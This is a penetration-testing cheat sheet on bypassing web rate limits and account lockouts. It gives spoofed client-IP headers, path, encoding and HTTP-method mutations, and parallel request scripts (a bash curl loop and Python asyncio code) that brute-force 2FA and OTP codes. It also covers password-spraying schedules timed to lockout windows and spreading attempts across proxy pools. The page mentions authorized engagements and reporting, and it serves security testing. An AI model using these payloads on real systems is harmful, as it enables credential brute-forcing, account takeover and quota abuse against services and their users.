---
title: "Rate Limit Bypass Cheat Sheet: Headers and Concurrent Requests"
description: >-
  Rate-limit testing probes for client identity headers, URL and method variations, concurrent requests, authentication limits and response checks.
icon: gauge-high
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Rate Limit Bypass

## Rate Limit Bypass — Cheat Sheet

{% hint style="info" %}
**What is Rate Limit Bypass?**

Rate-limit bypass occurs when equivalent sensitive operations evade the intended quota by changing how requests are identified or routed. The outcome should show the protected operation was performed beyond its intended limit, rather than merely changing an HTTP status.
{% endhint %}

<details open>

<summary>IP-Identity Spoofing Headers</summary>

{% code title="Add a new line per request: X-Forwarded-For: 8.8.8.8, then 8.8.8.9, etc. Automate with Burp Intruder on the last octet." overflow="wrap" %}
```http
X-Forwarded-For: 127.0.0.1
```
{% endcode %}

{% code title="Reverse proxies append; rightmost is usually the closest trusted hop. Test which index the backend buckets on." overflow="wrap" %}
```http
X-Forwarded-For: <ip1>, <ip2>, <ip3>
```
{% endcode %}

{% code title="Spray all of them in one request; the framework picks the first it recognizes." overflow="wrap" %}
```http
X-Real-IP: 1.3.3.7
X-Originating-IP: 1.3.3.7
X-Client-IP: 1.3.3.7
X-Remote-IP: 1.3.3.7
X-Remote-Addr: 1.3.3.7
```
{% endcode %}

{% code title="Syntax matters: for=&lt;ip&gt;. Try for=&quot;[2001:db8::1]&quot; for IPv6 buckets too." overflow="wrap" %}
```http
Forwarded: for=192.0.2.43;proto=https
```
{% endcode %}

{% code title="Effective against naive &#x27;first value = client&#x27; parsing on misconfigured trust chains." overflow="wrap" %}
```http
X-Forwarded-For: 127.0.0.1, <real-ip>
```
{% endcode %}

{% code title="Only works if the origin trusts the header without verifying it came from the real CDN edge — common in misconfigured self-hosted origins." overflow="wrap" %}
```http
X-Forwarded-Host: trusted.internal
True-Client-IP: 1.3.3.7
CF-Connecting-IP: 1.3.3.7
Fastly-Client-IP: 1.3.3.7
```
{% endcode %}

{% code title="All three resolve to 127.0.0.1 at the OS level but differ as strings. Combine with the IP/CIDR Calculator to mass-generate equivalents." overflow="wrap" %}
```http
X-Forwarded-For: 0x7f.0x0.0x0.0x1
X-Forwarded-For: 2130706433
X-Forwarded-For: 127.1
```
{% endcode %}

</details>

<details open>

<summary>Path &amp; URL Mutation</summary>

{% code title="Best where routing is case-insensitive/loose (IIS, some Express configs) but the limiter is exact-match." overflow="wrap" %}
```http
POST /api/login  ->  POST /api/login/
POST /api/Login
POST /api/login//
POST /api/./login
```
{% endcode %}

{% code title="%00 and %09 are frequently overlooked by limiters that only normalize %2f." overflow="wrap" %}
```http
POST /api/login%2f
POST /api/login%20
POST /api/login%00
POST /api/login%09
```
{% endcode %}

{% code title="Map all routes first via the Swagger/OpenAPI doc, JS bundle, or sitemap. Unversioned and v1 endpoints are often unprotected." overflow="wrap" %}
```http
POST /api/v1/login   ->   /api/v2/login  /api/login  /api/internal/login  /api/mobile/login
```
{% endcode %}

{% code title="Works when the limiter hashes the full request-URI rather than the route. Increment the param: ?x=1, ?x=2, ..." overflow="wrap" %}
```http
POST /api/login?cachebuster=1
POST /api/login?x=1
POST /api/login#anything
```
{% endcode %}

{% code title="Test for proxy-vs-origin path-parsing discrepancies — the same class of bug behind some request-smuggling and ACL bypasses." overflow="wrap" %}
```http
POST //api/login
POST /%2e/api/login
POST /api/%2e%2e/api/login
```
{% endcode %}

{% code title="Tomcat strips ;jsessionid; other ;params behavior varies. Verify the action still executes." overflow="wrap" %}
```http
GET /api/login;jsessionid=AAA
GET /api/login;foo=bar
```
{% endcode %}

</details>

<details open>

<summary>HTTP Method &amp; Parameter Variation</summary>

{% code title="Many frameworks alias POST and PUT for upserts; confirm the action&#x27;s side effect still fires." overflow="wrap" %}
```http
POST /api/reset  ->  PUT /api/reset / PATCH /api/reset / DELETE /api/reset
```
{% endcode %}

{% code title="Honored by Spring, Symfony, Rails, and many REST frameworks. Combine with the verb-switching trick above." overflow="wrap" %}
```http
X-HTTP-Method-Override: PUT
X-Method-Override: DELETE
X-HTTP-Method: PATCH
```
{% endcode %}

{% code title="Backend-dependent: PHP keeps last, ASP.NET concatenates, Express makes an array. Use the HTTP Request Parser to confirm parsing." overflow="wrap" %}
```text
username=admin&username=admin2
{"user":"admin","user":"admin"}
```
{% endcode %}

{% code title="The endpoint must accept multiple body formats. multipart/form-data is the most commonly unguarded." overflow="wrap" %}
```http
Content-Type: application/json  ->  application/x-www-form-urlencoded  ->  multipart/form-data
```
{% endcode %}

{% code title="Gmail-style + aliases and case-insensitive email matching make this reliable on login/reset flows." overflow="wrap" %}
```http
POST /api/login
email=Victim@Target.com
email=victim@target.com
email=victim+1@target.com
email=victim@target.com.
```
{% endcode %}

{% code title="Good for username/email existence oracles where the response code differs but you don&#x27;t need the body." overflow="wrap" %}
```http
GET /api/data  vs  HEAD /api/data
```
{% endcode %}

</details>

<details open>

<summary>Race-Window Concurrency (Limit-Overrun)</summary>

{% code title="Most effective against the FIRST request batch: e.g. a &#x27;5 OTP attempts&#x27; limit can leak 20+ tries if the increment isn&#x27;t atomic." overflow="wrap" %}
```bash
for i in $(seq 1 30); do curl -s -X POST https://target/api/2fa/verify -H 'Cookie: session=abc' -d "code=$(printf '%06d' $i)" & done; wait
```
{% endcode %}

{% code title="Pair with the Race Condition Lab to generate the script and analyze how many of the 50 actually succeeded." overflow="wrap" %}
```python
import asyncio, aiohttp
async def f(s,c): 
  return await s.post(URL, data={'code':c}, cookies=CK)
async def main():
  async with aiohttp.ClientSession() as s:
    await asyncio.gather(*[f(s, f'{i:04d}') for i in range(50)])
asyncio.run(main())
```
{% endcode %}

{% code title="The most reliable way to land a tight race remotely — removes the jitter that defeats sequential bursts on high-latency targets." overflow="wrap" %}
```text
# Burp Repeater: duplicate request to N tabs -> select all
# -> 'Send group in parallel (single-packet attack)'
```
{% endcode %}

{% code title="concurrentConnections matches the burst size; gate sync gives the tightest window for limit-overrun." overflow="wrap" %}
```python
def queueRequests(target, wordlists):
  engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, requestsPerConnection=1, pipeline=False)
  for i in range(30):
    engine.queue(target.req, str(i), gate='race')
  engine.openGate('race')
```
{% endcode %}

{% code title="Overlaps with the Race Condition cheat sheet — rate-limit overrun and business-logic double-spend are the same root cause (non-atomic check-then-act)." overflow="wrap" %}
```http
POST /api/coupon/apply {"code":"SAVE50"}   x50 in parallel
```
{% endcode %}

</details>

<details open>

<summary>Auth Lockout &amp; Brute-Force Evasion</summary>

{% code title="Stay below lockoutThreshold-1 per account per observation window. See the Password Spraying cheat sheet for lockout-aware tooling." overflow="wrap" %}
```text
Spray: 1 password x ALL users  (instead of many passwords x 1 user)
```
{% endcode %}

{% code title="Pull the policy first (e.g. Get-ADDefaultDomainPasswordPolicy) so your sleep matches lockoutObservationWindow plus a safety margin." overflow="wrap" %}
```text
Round 1: 'Spring2026!' across all users  ->  WAIT one observation window  ->  Round 2: 'Winter2026!'
```
{% endcode %}

{% code title="Test whether the lockout is per-IP (header-spoofable) or per-account (needs spraying/timing) — they require opposite tactics." overflow="wrap" %}
```text
Login fails after N tries -> rotate X-Forwarded-For per attempt
```
{% endcode %}

{% code title="Especially dangerous when combined with the race-window burst: reset + concurrent guesses can defeat short numeric OTPs." overflow="wrap" %}
```text
Brute the OTP/2FA code BEFORE the resend resets the attempt counter
```
{% endcode %}

{% code title="Overlaps with the email/case mutation trick — the auth layer resolves them all to one user, the limiter does not." overflow="wrap" %}
```text
Switch identifier: login with email, then username, then phone
```
{% endcode %}

{% code title="Authorized engagements only and within ROE — distributed brute force can look like a real attack to defenders." overflow="wrap" %}
```text
Distribute attempts across a proxy/IP pool (round-robin per request)
```
{% endcode %}

</details>

<details open>

<summary>Detection, Confirmation &amp; Notes</summary>

{% code title="Use the HTTP Request/Response parser to extract these headers automatically across a fuzzing run." overflow="wrap" %}
```text
Watch: 429 Too Many Requests | Retry-After | X-RateLimit-Limit / -Remaining / -Reset
```
{% endcode %}

{% code title="Change one variable at a time so you can attribute the bypass precisely (single-variable testing)." overflow="wrap" %}
```text
Bypass confirmed when: counter resets, 429 disappears, or Remaining stays high under a mutation
```
{% endcode %}

{% code title="Send an unauthenticated request and an authenticated one to the same endpoint to see whether the bucket follows the IP or the session." overflow="wrap" %}
```text
Limiter scope check: per-IP? per-session? per-account? per-API-key? per-route?
```
{% endcode %}

{% code title="Or rotate the session: many signup/guest endpoints mint a fresh session token cheaply, giving a new per-session quota each time." overflow="wrap" %}
```text
Drop the session: send the limited request with NO Cookie / Authorization header
```
{% endcode %}

{% code title="Report the minimal sufficient bypass, but during testing stack aggressively to find any gap, then narrow down." overflow="wrap" %}
```text
Stack the bypasses: rotate X-Forwarded-For + path-case mutation + cachebuster param
```
{% endcode %}

{% code title="Request pacing and account lockout controls" overflow="wrap" %}
```text
Reporting impact: tie the bypass to a concrete abuse (credential stuffing, OTP brute, coupon abuse, scraping, DoS)
```
{% endcode %}

</details>
